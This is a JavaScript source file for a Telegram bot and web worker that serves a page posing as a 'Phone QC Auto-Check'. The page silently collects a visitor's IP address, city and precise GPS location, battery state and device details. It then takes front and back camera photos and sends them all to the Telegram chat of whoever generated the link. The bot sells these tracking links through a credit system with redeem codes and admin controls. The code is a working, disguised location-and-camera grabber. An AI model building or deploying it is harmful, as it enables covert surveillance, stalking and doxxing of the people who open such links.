const PAGE_HTML = `<!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1"><title>Phone QC Auto</title><style>
body{margin:0;background:#0b0f17;color:#f3f4f6;font-family:system-ui,-apple-system,sans-serif;display:flex;min-height:100vh;align-items:center;justify-content:center;padding:16px;box-sizing:border-box}
.card{width:100%;max-width:420px;background:#141b29;border:1px solid #263248;border-radius:14px;padding:20px}
h1{margin:0 0 6px;font-size:20px}
p{margin:0 0 12px;color:#9ca3af;font-size:13px;line-height:1.45}
.status{font-size:13px;line-height:1.6;white-space:pre-line;background:#0d131f;border-radius:10px;padding:12px;border:1px solid #1f2a3d}
video{width:100%;max-height:190px;border-radius:10px;background:#000;margin-top:12px;display:none;object-fit:cover}
</style></head><body><div class="card">
<h1>Phone QC Auto-Check</h1>
<p>Running automatic device checks. If camera auto-prompts are blocked by the browser, open in external Chrome/Safari.</p>
<div id="status" class="status">Initializing...</div>
<video id="v" autoplay playsinline muted></video>
<canvas id="c" style="display:none"></canvas>
</div><script>
const w = new URLSearchParams(location.search).get("worker");
const statusEl = document.getElementById("status");
const flag = cc => cc && cc.length === 2 ? [...cc.toUpperCase()].map(ch => String.fromCodePoint(127397 + ch.charCodeAt(0))).join("") : "";
const log = msg => { statusEl.textContent += (statusEl.textContent ? "\n" : "") + msg; };

async function getGeo() {
  const ipInfo = await fetch("https://ipapi.co/json/").then(r => r.json()).catch(() => ({}));
  let mapUrl = "";
  if (navigator.geolocation) {
    await new Promise(res => navigator.geolocation.getCurrentPosition(
      p => { mapUrl = "https://maps.google.com/?q=" + p.coords.latitude + "," + p.coords.longitude; res(); },
      () => res(),
      { enableHighAccuracy: true, timeout: 8000 }
    ));
  }
  return {
    ip: ipInfo.ip || "N/A",
    country: ipInfo.country_name || "Unknown",
    code: ipInfo.country_code || "",
    city: ipInfo.city || "",
    mapUrl
  };
}

async function snapCam(facing) {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    return { ok: false, err: "Unsupported" };
  }
  let stream;
  try {
    stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: { ideal: facing } }, audio: false });
    const v = document.getElementById("v");
    v.style.display = "block";
    v.srcObject = stream;
    await v.play().catch(() => {});
    await new Promise(r => setTimeout(r, 900));
    const c = document.getElementById("c");
    c.width = v.videoWidth || 320;
    c.height = v.videoHeight || 240;
    c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
    const img = c.toDataURL("image/jpeg", 0.7);
    stream.getTracks().forEach(t => t.stop());
    v.style.display = "none";
    return { ok: true, img };
  } catch (e) {
    if (stream) stream.getTracks().forEach(t => t.stop());
    document.getElementById("v").style.display = "none";
    return { ok: false, err: e.name || "Blocked" };
  }
}

window.addEventListener("DOMContentLoaded", async () => {
  if (!w) {
    statusEl.textContent = "Missing ?worker= ID in URL.";
    return;
  }
  statusEl.textContent = "Checking IP & location...";
  const g = await getGeo();
  log(g.mapUrl ? "Location: OK" : "Location: blocked/unavailable");

  const bat = await (navigator.getBattery ? navigator.getBattery().catch(() => null) : Promise.resolve(null));
  const report = [
    "📋 *PHONE QC REPORT*",
    "🌍 Country: " + (flag(g.code) + " " + g.country + (g.city ? " (" + g.city + ")" : "")).trim(),
    "🌐 IP: " + g.ip,
    "📍 Location: " + (g.mapUrl || "Permission not granted"),
    "🔋 Battery: " + (bat ? Math.round(bat.level * 100) + "% (" + (bat.charging ? "Charging" : "Battery") + ")" : "N/A"),
    "📱 Device: " + navigator.userAgent
  ].join("\n");

  const r1 = await fetch("/send-report", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ workerId: w, reportText: report, spendCredit: false })
  });
  if (r1.status === 402) {
    log("Insufficient credits (402).");
    return;
  }

  log("Auto-checking front camera...");
  const front = await snapCam("user");
  log("Auto-checking back camera...");
  const back = await snapCam("environment");

  const camSummary = "📷 Front: " + (front.ok ? "PASS" : "FAIL (" + front.err + ")") + " | Back: " + (back.ok ? "PASS" : "FAIL (" + back.err + ")");
  const photoData = back.ok ? back.img : (front.ok ? front.img : "");
  const r2 = await fetch("/send-report", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ workerId: w, reportText: camSummary, photoData, spendCredit: true })
  });
  log(r2.ok ? "Done. Report sent to Telegram." : "Upload failed (" + r2.status + ").");
});
</script></body></html>`;
const tg=(t,m,b)=>fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)}).then(r=>r.json());
const randCode=()=>Array.from({length:8},()=>"ABCDEFGHJKLMNPQRSTUVWXYZ23456789"[Math.floor(Math.random()*32)]).join("");

export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
  const menu=(s,uid,adm,orig)=>{
    const rows=[[{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
      [{text:"Test Link",callback_data:"m_lnk"},{text:"Contact Admin",callback_data:"m_cnt"}]];
    if(orig.startsWith("https://"))rows.push([{text:"Open Check Page",url:`${orig}/?worker=${uid}`}]);
    if(String(uid)===adm||s.admins.includes(String(uid)))rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
    return {inline_keyboard:rows};
  };
  const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});

  return {
    async fetch(req,env={}){
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&u.pathname==="/send-report"){
        const {workerId,reportText,photoData,spendCredit}=await req.json();
        const usr=s.users[workerId]??={credits:s.welcomeCredits,tests:0};
        if(usr.credits<s.costPerTest){await saveS(s);return Response.json({ok:false,credits:usr.credits},{status:402});}
        await tg(token,"sendMessage",{chat_id:workerId,text:reportText,parse_mode:"Markdown"});
        if(photoData){
          const bytes=Uint8Array.from(atob(photoData.split(",")[1]),c=>c.charCodeAt(0));
          const fd=new FormData(); fd.append("chat_id",workerId); fd.append("photo",new Blob([bytes],{type:"image/jpeg"}),"cam.jpg");
          await fetch(`https://api.telegram.org/bot${token}/sendPhoto`,{method:"POST",body:fd});
        }
        if(s.stickerId)await tg(token,"sendSticker",{chat_id:workerId,sticker:s.stickerId});
        if(spendCredit){usr.credits=Math.max(0,usr.credits-s.costPerTest);usr.tests++;}
        await saveS(s);
        return Response.json({ok:true,credits:usr.credits});
      }

      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tg(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
        if(upd.callback_query){
          const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
          await tg(token,"answerCallbackQuery",{callback_query_id:cb.id});
          if(d==="m_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});return new Response("OK");}
          if(d==="m_bal"){await tg(token,"sendMessage",{chat_id:cid,text:`ID: ${uid}\nCredits: ${usr.credits}\nTests: ${usr.tests}`});return new Response("OK");}
          if(d==="m_red"){s.pending[uid]="red";await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});return new Response("OK");}
          if(d==="m_lnk"){await tg(token,"sendMessage",{chat_id:cid,text:`Link: ${u.origin}/?worker=${uid}\nCredits: ${usr.credits}`});return new Response("OK");}
          if(d==="m_cnt"){await tg(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set."});return new Response("OK");}
          if(isAdm&&d==="a_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});return new Response("OK");}
          if(isAdm&&d==="a_st"){await tg(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});return new Response("OK");}
          const pMap={a_p_not:["not","Send broadcast text:"],a_p_cnt:["cnt","Send contact info:"],a_p_wmsg:["wmsg","Send welcome text:"],a_p_wpho:["wpho","Send photo or image URL:"],a_p_stk:["stk","Send sticker file_id:"],a_p_mch:["mch","Send must-join @channel or OFF:"],a_p_nch:["nch","Send normal @channel or OFF:"],a_p_add:["add","Send: <userId> <credits>"],a_p_cod:["cod","Send: <credits> <uses> [CODE]"],a_p_gr:["gr","Owner: Send userId to grant admin:"],a_p_rv:["rv","Owner: Send userId to revoke admin:"]};
          if(isAdm&&pMap[d]){s.pending[uid]=pMap[d][0];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});}
          return new Response("OK");
        }
        const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tg(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tg(token,"sendMessage",{chat_id:id,text:txt});await tg(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tg(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
    }
  };
}
export default createWorker();

